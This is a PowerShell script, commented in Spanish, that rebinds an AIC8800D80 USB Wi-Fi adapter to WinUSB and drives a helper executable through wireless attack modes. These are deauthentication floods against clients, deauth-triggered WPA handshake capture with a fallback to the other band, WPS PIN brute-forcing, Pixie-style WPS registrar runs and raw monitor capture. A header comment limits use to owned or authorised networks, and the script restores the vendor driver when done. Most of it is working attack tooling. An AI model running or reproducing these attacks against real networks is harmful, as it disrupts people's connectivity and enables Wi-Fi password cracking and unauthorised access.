# aic_deauth.ps1 — E0-32. Deauth AIC8800D80 por WinUSB con rebind reversible.
# Auto-eleva (UAC). Log absoluto. Restaura siempre vendor aicusbwifi/oem410.inf.
# SIN FIRMWARE(8). Solo redes propias/autorizadas.
param(
    [Parameter(Mandatory=$true)] [string]$Bssid,
    [Parameter(Mandatory=$true)] [int]$Freq,
    [string]$Client = '',
    [int]$FloodSecs = 10,
    [int]$Reason = 1,
    [int]$TailSecs = 10,
    [int]$Count = 5,
    [string]$Pcap = '',
    [string]$SsidHex = '',
    [string]$Pin = '12345670',
    [string]$AltBssid = '',
    [int]$AltFreq = 0,
    [string]$AltPcap = '',
    [string]$Freqs = '',
    [string]$Mode = 'kick',
    [string]$InstanceId = 'USB\VID_A69C&PID_8D83\20220103',
    [string]$VendorService = 'aicusbwifi',
    [string]$VendorInf = 'oem410.inf',
    [string]$LogPath = 'C:\Users\Public\aic_deauth_app.log',
    [string]$ResultPath = 'C:\Users\Public\aic_deauth_app.result',
    [string]$UsbInf = '',
    [string]$VendorInfPath = '',
    [string]$Exe = '',
    [int]$WpsMaxAttempts = 0,
    [int]$WpsDelayMs = -1,
    [int]$WpsStepTimeoutMs = 0,
    [string]$ProgressPath = '',
    [string]$CancelPath = ''
)

$ErrorActionPreference = 'Stop'

function Log([string]$m) { "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff') $m" | Out-File $LogPath -Append -Encoding utf8 }

# Resultado sin BOM (PowerShell 5.1 `Set-Content -Encoding utf8` mete EF BB BF;
# el parser de la app leía result=None en TODAS las capturas, 2026-12-09).
function Write-Ascii([string]$Path, [string]$Text) {
    [IO.File]::WriteAllText($Path, $Text, (New-Object System.Text.ASCIIEncoding))
}

# ---- re-elevacion UAC (padre no-admin vuelve sin stdout) ----
$principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    $argList = @('-NoProfile','-ExecutionPolicy','Bypass','-File',"`"$PSCommandPath`"")
    foreach ($k in $PSBoundParameters.Keys) {
        $v = $PSBoundParameters[$k]
        $argList += @("-$k", "`"$v`"")
    }
    $p = Start-Process powershell -ArgumentList $argList -Verb RunAs -Wait -PassThru
    exit $p.ExitCode
}

# ---- resolver rutas (sin hardcode) ----
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
if (-not $Exe)        { $Exe = Join-Path $scriptDir 'target\release\aic_fw.exe' }
if (-not $UsbInf)     { $UsbInf = Join-Path $scriptDir 'aic_winusb_pkg\aic8800_winusb.inf' }
if (-not $VendorInfPath) { $VendorInfPath = Join-Path $env:windir "INF\$VendorInf" }

Set-Content $LogPath "=== AIC8800D80 aic_deauth E0-32 $Bssid/$Freq client=$Client ===" -Encoding utf8
Write-Ascii $ResultPath 'result=pending'

# 1.0.110: otra unidad AIC8800 (otro puerto/serie) tiene OTRO InstanceId
# (sufijo distinto de \20220103): resolver por VID&PID si el exacto no está.
if (-not (Get-PnpDevice -InstanceId $InstanceId -PresentOnly -ErrorAction SilentlyContinue)) {
    $alt = Get-PnpDevice -PresentOnly -ErrorAction SilentlyContinue |
        Where-Object { $_.InstanceId -like 'USB\VID_A69C&PID_8D83\*' } |
        Select-Object -First 1
    if ($alt) { Log "InstanceId por defecto no presente; usando detectado: $($alt.InstanceId)"; $InstanceId = $alt.InstanceId }
}

$usbCat = [System.IO.Path]::ChangeExtension($UsbInf, '.cat')

Add-Type -TypeDefinition @'
using System; using System.Runtime.InteropServices;
public static class AicDriverSwitch {
  [DllImport("newdev.dll", CharSet=CharSet.Unicode, SetLastError=true)]
  public static extern bool UpdateDriverForPlugAndPlayDevices(IntPtr hwndParent,string hardwareId,string fullInfPath,uint installFlags,out bool rebootRequired);
}
'@

function Get-Prop([string]$id,[string]$key) { (Get-PnpDeviceProperty -InstanceId $id -KeyName $key -ErrorAction SilentlyContinue).Data }
function Get-Binding { "$(Get-Prop $InstanceId 'DEVPKEY_Device_Service') / $(Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath')" }

$switched = $false
$originalNoHalt = $env:AIC_NOHALT
$resultCode = 1

try {
    # preflight
    foreach ($p in @($UsbInf,$usbCat,$VendorInfPath,$Exe)) { if (-not (Test-Path $p)) { throw "Missing required file: $p" } }
    # El device puede no estar enumerado aun tras la restauracion del intento
    # anterior; esperar hasta 10 s antes de declararlo ausente (medido: intento
    # N+1 fallaba con 'AIC8800D80 no presente' justo tras restaurar vendor).
    $devWait=(Get-Date).AddSeconds(10)
    do {
        $dev = Get-PnpDevice -InstanceId $InstanceId -PresentOnly -ErrorAction SilentlyContinue
        if ($dev) { break }
        Start-Sleep -Milliseconds 500
    } while ((Get-Date) -lt $devWait)
    if (-not $dev) { throw "AIC8800D80 no presente: $InstanceId" }
    $curSvc = Get-Prop $InstanceId 'DEVPKEY_Device_Service'
    $curInf = Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
    Log "Initial binding: $curSvc / $curInf"
    $alreadyWinUsb = $curSvc -match 'WinUSB'
    if (-not $alreadyWinUsb -and ($curSvc -notmatch $VendorService -or $curInf -ne $VendorInf)) {
        throw "Binding vendor inesperado; rechazo rebind: $(Get-Binding)"
    }

    if ($alreadyWinUsb) {
        Log "WARN: ya en WinUSB ($curSvc / $curInf); reutilizando binding, se restaurará vendor al final"
        $switched = $true
    } else {
        # stage WinUSB package
        & pnputil /add-driver $UsbInf 2>&1 | ForEach-Object { Log "$_" }
        if ($LASTEXITCODE -ne 0) { throw "staging WinUSB fallo $LASTEXITCODE" }

        $reboot=$false
        $ok=[AicDriverSwitch]::UpdateDriverForPlugAndPlayDevices([IntPtr]::Zero,'USB\VID_A69C&PID_8D83',$UsbInf,1,[ref]$reboot)
        if (-not $ok -or $reboot) { throw "rebind WinUSB fallo reboot=$reboot err=$([Runtime.InteropServices.Marshal]::GetLastWin32Error())" }
        $switched=$true

        $deadline=(Get-Date).AddSeconds(30)
        do {
            Start-Sleep -Milliseconds 500
            $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'
        } while ($svc -notmatch 'WinUSB' -and (Get-Date) -lt $deadline)
        if ($svc -notmatch 'WinUSB') { throw "WinUSB no quedo bindeado: $svc" }
        Log "WinUSB bound: $svc"

        # 1.0.135: tras el rebind a WinUSB, reiniciar el device y esperar
        # re-enumeracion. Tras restore/rebind previos el open del worker podia
        # quedar colgado sin ninguna linea de log (medido 22/12). Si el restart
        # falla o no confirma, se sigue: el worker puede abrir igual.
        $null = & pnputil /restart-device $InstanceId 2>&1 | ForEach-Object { Log "restart: $_" }
        $restartDeadline = (Get-Date).AddSeconds(20)
        do {
            Start-Sleep -Milliseconds 500
            $svc = Get-Prop $InstanceId 'DEVPKEY_Device_Service'
            $present = Get-PnpDevice -InstanceId $InstanceId -PresentOnly -ErrorAction SilentlyContinue
        } while ((-not $present -or $svc -notmatch 'WinUSB') -and (Get-Date) -lt $restartDeadline)
        if ($svc -match 'WinUSB' -and $present) {
            Log "WinUSB re-enumerado tras restart: $svc"
        } else {
            Log "WARN: restart/re-enum no confirmado ($svc / present=$($null -ne $present)); se sigue"
        }
    }

    $env:AIC_NOHALT='1'
    if ($Mode -eq 'scan') {
        # read-only: escanea clientes, NO transmite (count=0)
        $scanSecs = [Math]::Max(1,$FloodSecs); $obs = [Math]::Max(1,$TailSecs)
        $args = @('aic_deauth_client', $Bssid, "$Freq", "$scanSecs", "0", "$obs")
    } elseif ($Mode -eq 'monitor') {
        # RX monitor por USB crudo WinUSB (medido): crea la monitor vif una vez
        # y reconfigura el canal por ME_CONFIG_MONITOR_REQ. Escribe .pcap
        # (DLT 105, 802.11 crudo). No transmite.
        $secs = [Math]::Max(1, [Math]::Min(120, $TailSecs))
        $freqArg = if ($Freqs) { $Freqs } else { "$Freq" }
        $pcapArg = if ($Pcap) { $Pcap } else { 'C:\Users\Public\aic_mon.pcap' }
        $args = @('monmulti', $freqArg, "$secs", $pcapArg)
    } elseif ($Mode -eq 'wpsprobe') {
        # E0-46 F3/F4: WPS enrollee PIN nativo. `-Pin auto[:P1:P2]` recorre el
        # planificador por mitades; `-WpsMaxAttempts` es el tope (config).
        $args = @('aic_wps_probe', $Bssid, "$Freq", $SsidHex, $Pin)
        if ($WpsMaxAttempts -gt 0 -or $WpsDelayMs -ge 0 -or $WpsStepTimeoutMs -gt 0) {
            $d = if ($WpsDelayMs -ge 0) { $WpsDelayMs } else { 200 }
            $t = if ($WpsStepTimeoutMs -gt 0) { $WpsStepTimeoutMs } else { 15000 }
            $args += @("$WpsMaxAttempts", "$d", "$t")
        }
        if ($ProgressPath) { $env:AIC_WPS_PROGRESS_FILE = $ProgressPath }
        if ($CancelPath) { $env:AIC_WPS_CANCEL_FILE = $CancelPath }
    } elseif ($Mode -eq 'wpsreg') {
        # E0-46 F6: AIC registrador (Pixie live) known-PIN. Args: BSSID freq SSIDHEX PIN [step_timeout_ms].
        # El worker aic_fw.exe aic_wps_registrar asocia por el enlace asociado/stale y
        # corre M1-M7 como registrador; M4/M6 usan el PIN para R-Hash1/2.
        $args = @('aic_wps_registrar', $Bssid, "$Freq", $SsidHex, $Pin)
        if ($WpsStepTimeoutMs -gt 0) { $args += "$WpsStepTimeoutMs" }
        if ($ProgressPath) { $env:AIC_WPS_PROGRESS_FILE = $ProgressPath }
        if ($CancelPath) { $env:AIC_WPS_CANCEL_FILE = $CancelPath }
    } elseif ($Mode -eq 'staprobe') {
        # Sonda vif monitor (cont.176): auth/assoc raw. Args: BSSID freq [ssid_hex]
        $args = @('aic_sta_probe', $Bssid, "$Freq", $SsidHex)
    } elseif ($Mode -eq 'smprobe') {
        # Sonda SM_CONNECT (TASK_SM): asociacion por MLME del firmware.
        $args = @('aic_sm_probe', $Bssid, "$Freq", $SsidHex)
    } elseif ($Mode -eq 'stafilter') {
        # Sonda MM_SET_FILTER en vif STA (iter.6c WPS): FREQ BSSID SSIDHEX.
        $args = @('aic_sta_filter_probe', "$Freq", $Bssid, $SsidHex)
    } elseif ($Mode -eq 'capture') {
        # D-13: deauth (count>0) + captura EAPOL a .pcap (arg 11).
        # Sin -Client: descubre el cliente del AP en el scan (universal).
        $scanSecs = [Math]::Max(1,$FloodSecs); $obs = [Math]::Max(1,$TailSecs)
        $clientArg = if ([string]::IsNullOrWhiteSpace($Client)) { 'none' } else { $Client }
        $args = @('aic_deauth_client', $Bssid, "$Freq", "$scanSecs", "$Count", "$obs", 'fixed', $clientArg, 'vifmac', "$Reason", $Pcap, $SsidHex)
    } else {
        if (-not $Client) { throw "Mode kick requiere -Client MAC" }
        $args = @('aic_kick_flood', $Bssid, "$Freq", $Client, "$FloodSecs", "$Reason", "$TailSecs")
    }
    if ($Mode -in @('wpsprobe', 'wpsreg')) {
        # Nunca escribir el PIN en claro en el log (se devuelve a la UI).
        $shown = if ($Pin -match '^\d{7,8}$') { '********' } else { $Pin }
        $modeExe = if ($Mode -eq 'wpsprobe') { 'aic_wps_probe' } else { 'aic_wps_registrar' }
        Log "running: aic_fw.exe $modeExe (BSSID=$Bssid Freq=$Freq SsidHex=$SsidHex Pin=$shown step_timeout=$WpsStepTimeoutMs)"
    } else {
        Log "running: aic_fw.exe $($args -join ' ')"
    }
    $out = & $Exe @args 2>&1
    $out | ForEach-Object { Log "$_" }
    ($out | Out-String) | Out-File ($ResultPath + '.out') -Encoding utf8
    # Exit code REAL del exe (sin $LASTEXITCODE que se pisa con cmdlets nativos).
    Write-Ascii ($ResultPath + '.code') "$LASTEXITCODE"
    $resultCode = if ($LASTEXITCODE -eq 0) { 0 } else { 1 }

    # Si el exe no genero pcap (device ocupado por otra captura AIC en curso),
    # esperar a que se libere y reintentar UNA vez: es un fallo de concurrencia,
    # no de RF, y antes se reportaba como "pcap no generado".
    if ($Mode -eq 'capture' -and $Pcap -and -not (Test-Path $Pcap)) {
        Log "pcap ausente tras el primer intento; esperando a que el device quede libre…"
        $wait=(Get-Date).AddSeconds(45)
        while((Get-Date) -lt $wait -and -not (Test-Path $Pcap)){ Start-Sleep -Seconds 2 }
        if (-not (Test-Path $Pcap)) {
            Log "reintento: aic_fw.exe $($args -join ' ')"
            $out2 = & $Exe @args 2>&1
            $out2 | ForEach-Object { Log "$_" }
            ($out2 | Out-String) | Out-File ($ResultPath + '.retry.out') -Encoding utf8
            Write-Ascii ($ResultPath + '.code') "$LASTEXITCODE"
            $out = @($out) + @($out2)
        }
    }

    # Doble banda (2026-12-04): un cliente dual-band puede reasociarse a la OTRA
    # banda del mismo SSID tras el deauth, donde esta captura no lo ve, o su M2
    # no se recibe en esta banda. Se reintenta la otra banda si NO se obtuvo el
    # M2 del cliente (antes se exigia "0 EAPOL", y un M1 suelto ya lo saltaba).
    if ($Mode -eq 'capture' -and $AltBssid -and $AltFreq -gt 0) {
        $firstTxt = ($out | Out-String)
        $hadPair = $firstTxt -match 'pair_client=1'
        if ($hadPair) {
            Log "alt-band: no se intenta (M1 y M2 del cliente observados; conversion pendiente)"
        } else {
            Log "alt-band: sin M1+M2 del cliente en esta banda; se intenta $AltBssid @ $AltFreq MHz"
            $altPcapArg = if ($AltPcap) { $AltPcap } else { $Pcap }
            $altArgs = @('aic_deauth_client', $AltBssid, "$AltFreq", "$scanSecs", "$Count", "$obs", 'fixed', $clientArg, 'vifmac', "$Reason", $altPcapArg, $SsidHex)
            Log "running alt-band: aic_fw.exe $($altArgs -join ' ')"
            $altOut = & $Exe @altArgs 2>&1
            $altOut | ForEach-Object { Log "$_" }
            ($altOut | Out-String) | Out-File ($ResultPath + '.alt.out') -Encoding utf8
        }
    }
}
catch {
    $resultCode = 1
    Log "ERROR: $_"
}
finally {
    if ($null -eq $originalNoHalt) { Remove-Item Env:AIC_NOHALT -ErrorAction SilentlyContinue } else { $env:AIC_NOHALT = $originalNoHalt }
    if ($switched) {
        $restored=$false
        $deadline=(Get-Date).AddSeconds(45)
        $iter=0; $updLogged=$false
        do {
            $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'
            $inf=Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
            if ($svc -match $VendorService -and $inf -eq $VendorInf) { $restored=$true; break }
            # 1.0.109: UpdateDriver cada ~16 s con su retorno registrado una
            # vez (antes: cada 2 s y el retorno se descartaba en silencio).
            if (($iter % 8) -eq 0) {
                $reboot=$false
                $updOk=[AicDriverSwitch]::UpdateDriverForPlugAndPlayDevices([IntPtr]::Zero,'USB\VID_A69C&PID_8D83',$VendorInfPath,1,[ref]$reboot)
                if (-not $updOk -and -not $updLogged) { Log "UpdateDriverForPlugAndPlayDevices sin efecto (retorno=$updOk, reboot=$reboot)"; $updLogged=$true }
            }
            $iter++
            Start-Sleep -Seconds 2
        } while ((Get-Date) -lt $deadline)
        if (-not $restored) {
            & pnputil /add-driver $VendorInfPath /install 2>&1 | ForEach-Object { Log "$_" }
            # 1.0.109: reiniciar el dispositivo y SONDEAR el binding hasta
            # 30 s (medido 2026-12-11: un solo chequeo a los 5 s declaró
            # CRITICAL con el paquete instalado pero aún no conmutado).
            & pnputil /restart-device $InstanceId 2>&1 | ForEach-Object { Log "$_" }
            $deadline2=(Get-Date).AddSeconds(30)
            do {
                $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'; $inf=Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
                if ($svc -match $VendorService -and $inf -eq $VendorInf) { $restored=$true; break }
                Start-Sleep -Seconds 2
            } while ((Get-Date) -lt $deadline2)
        }
        if (-not $restored) { $resultCode=2; Log "CRITICAL: vendor no restaurado: $(Get-Binding)" } else { Log "Vendor restored: $(Get-Binding)" }
    }
    Write-Ascii $ResultPath "result=$resultCode"
    Log "=== END result=$resultCode ==="
}

exit $resultCode
